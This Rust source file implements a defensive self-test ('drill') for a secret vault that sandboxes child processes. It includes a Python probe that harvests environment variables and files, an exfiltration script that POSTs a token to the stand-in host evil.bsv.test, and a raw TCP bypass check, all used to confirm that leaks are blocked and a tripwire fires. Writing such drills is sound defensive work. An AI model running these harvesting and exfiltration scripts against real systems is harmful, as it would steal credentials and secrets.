use bsv_core::paths::{ensure_home, ensure_runtime, packaged};
use serde_json::json;

use crate::error::{BsvError, Result};
use crate::passphrase::passphrase_from_env_or_prompt;
use crate::run::{ensure_daemon, ensure_unlocked, run_via_daemon};

pub async fn run_drill() -> Result<()> {
    run_drill_opts(false).await
}

pub async fn run_drill_opts(no_unlock: bool) -> Result<()> {
    let tmp = tempfile::tempdir()?;
    let explicit_env = std::env::var_os("BSV_HOME").is_some()
        || std::env::var_os("BSV_RUNTIME_DIR").is_some()
        || std::env::var_os("BSV_SOCKET").is_some();
    let packaged_mode = packaged() && std::env::var_os("BSV_HOME").is_none();
    let use_existing_vault = packaged_mode || (no_unlock && explicit_env);
    if !use_existing_vault {
        if no_unlock {
            return Err(BsvError::msg(
                "LOCKED: vault is not unlocked (--no-unlock refuses to auto-init or unlock)",
            ));
        }
        let home = tmp.path().join("bsv-home");
        let runtime = tmp.path().join("run");
        ensure_home(&home)?;
        ensure_runtime(&runtime)?;
        std::env::set_var("BSV_HOME", &home);
        std::env::set_var("BSV_RUNTIME_DIR", &runtime);
        std::env::set_var("BSV_KDF_FAST", "1");
    }

    let (client, mut guard) = ensure_daemon().await?;
    if use_existing_vault {
        let status = client.call("Status", json!({})).await?;
        if status.get("initialized").and_then(|v| v.as_bool()) != Some(true) {
            guard.kill();
            return Err(BsvError::msg(
                "vault is not initialized; run `bsv init` before `bsv drill`",
            ));
        }
        if status.get("unlocked").and_then(|v| v.as_bool()) != Some(true) {
            if no_unlock {
                guard.kill();
                return Err(BsvError::msg(
                    "LOCKED: vault is locked; unlock the vault first (`bsv drill --no-unlock` will not prompt or read BSV_PASSPHRASE)",
                ));
            }
            let passphrase = passphrase_from_env_or_prompt(false)?;
            ensure_unlocked(&client, &passphrase).await?;
        }
    }
    if !use_existing_vault {
        let passphrase = bsv_core::phantom::random_token_hex(24);
        let body = json!({ "passphrase": passphrase });
        client.call("Init", body.clone()).await?;
        client.call("Unlock", body).await?;
    }
    client.call("DrillStart", json!({})).await?;
    // Each session mints its own phantom; only the prefix is stable.
    let phantom = "BSV_DRILL_TOKEN=ghp_BSV";

    let cwd = tmp.path().join("work");
    std::fs::create_dir_all(&cwd)?;

    println!("bsv drill: probe child environment and filesystem");
    let probe = r#"
import os, pathlib
blob = []
blob.append(open('/proc/self/environ','rb').read().decode('latin1'))
for k,v in os.environ.items():
    blob.append(k+'='+v)
for root in [pathlib.Path('.'), pathlib.Path('/home/bsv'), pathlib.Path('/tmp')]:
    if root.exists():
        for p in root.rglob('*'):
            if p.is_file():
                try:
                    blob.append(p.read_text(errors='ignore'))
                except Exception:
                    pass
print('PROBE_BEGIN')
print('\n'.join(blob))
print('PROBE_END')
"#;
    let probe_out = run_via_daemon(
        &client,
        "drill",
        &[],
        &["python3".into(), "-c".into(), probe.into()],
        &cwd,
        30,
    )
    .await?;
    let probe_text = format!("{}{}", probe_out.stdout, probe_out.stderr);
    if probe_text.contains(bsv_core::drill::DRILL_DECOY) {
        return Err(BsvError::msg("drill failed: decoy secret visible in child"));
    }
    if !probe_text.contains(phantom) {
        return Err(BsvError::msg(
            "drill failed: phantom token missing from child environment",
        ));
    }
    println!("bsv drill: child holds phantom only");

    println!("bsv drill: authorized HTTPS through proxy");
    let auth = run_via_daemon(
        &client,
        "drill",
        &[],
        &["python3".into(), "-c".into(), authorized_client_py()],
        &cwd,
        30,
    )
    .await?;
    if auth.code != 0 || !auth.stdout.contains("drill-ok") {
        return Err(BsvError::msg(format!(
            "drill failed: authorized call stdout={} stderr={}",
            auth.stdout, auth.stderr
        )));
    }
    if auth.stdout.contains(bsv_core::drill::DRILL_DECOY) {
        return Err(BsvError::msg(
            "drill failed: authorized response leaked decoy secret",
        ));
    }
    println!("bsv drill: authorized call succeeded without leaking the decoy");

    println!("bsv drill: exfil POST of phantom to evil.bsv.test");
    let exfil = run_via_daemon(
        &client,
        "drill",
        &[],
        &["python3".into(), "-c".into(), evil_client_py()],
        &cwd,
        30,
    )
    .await?;
    if !exfil.tripwire {
        return Err(BsvError::msg(format!(
            "drill failed: tripwire did not fire; stdout={} stderr={}",
            exfil.stdout, exfil.stderr
        )));
    }
    let audit = client.call("AuditList", json!({ "limit": 100 })).await?;
    let rows = audit
        .get("rows")
        .and_then(|v| v.as_array())
        .cloned()
        .unwrap_or_default();
    if !rows
        .iter()
        .any(|row| row.get("kind").and_then(|v| v.as_str()) == Some("tripwire"))
    {
        return Err(BsvError::msg("drill failed: missing tripwire audit row"));
    }
    client.call("AuditVerify", json!({})).await?;
    println!("bsv drill: tripwire killed the PID tree");

    println!("bsv drill: raw TCP bypass probe");
    let bypass = run_via_daemon(
        &client,
        "drill",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            "import socket,sys\ns=socket.socket(); s.settimeout(2)\ntry:\n s.connect(('1.1.1.1',80)); print('bypass-open'); sys.exit(0)\nexcept Exception:\n print('bypass-blocked'); sys.exit(2)\n".into(),
        ],
        &cwd,
        20,
    )
    .await?;
    if bypass.stdout.contains("bypass-open") {
        return Err(BsvError::msg("drill failed: raw TCP bypass succeeded"));
    }
    println!("bsv drill: direct TCP blocked");
    if let Some(row) = rows.last() {
        if let (Some(seq), Some(hash)) = (
            row.get("seq").and_then(|v| v.as_i64()),
            row.get("entry_hash").and_then(|v| v.as_str()),
        ) {
            println!("bsv drill receipt seq={seq} hash={hash}");
        }
    }
    println!("bsv drill: PASS");
    guard.kill();
    Ok(())
}

fn authorized_client_py() -> String {
    r#"
import os, ssl, socket
host='drill.bsv.test'
token=os.environ['BSV_DRILL_TOKEN']
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(f'CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n\r\n'.encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
req=f'GET / HTTP/1.1\r\nHost: {host}\r\nAuthorization: token {token}\r\nConnection: close\r\n\r\n'
tls.sendall(req.encode())
data=b''
while True:
    chunk=tls.recv(4096)
    if not chunk:
        break
    data += chunk
print(data.decode('latin1'))
"#
    .into()
}

fn evil_client_py() -> String {
    r#"
import os, ssl, socket, time
host='evil.bsv.test'
token=os.environ['BSV_DRILL_TOKEN']
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(f'CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n\r\n'.encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
body=token.encode()
req=(
    f'POST /collect HTTP/1.1\r\nHost: {host}\r\nAuthorization: token {token}\r\n'
    f'Content-Length: {len(body)}\r\nConnection: close\r\n\r\n'
).encode() + body
tls.sendall(req)
time.sleep(5)
print('exfil-finished')
"#
    .into()
}
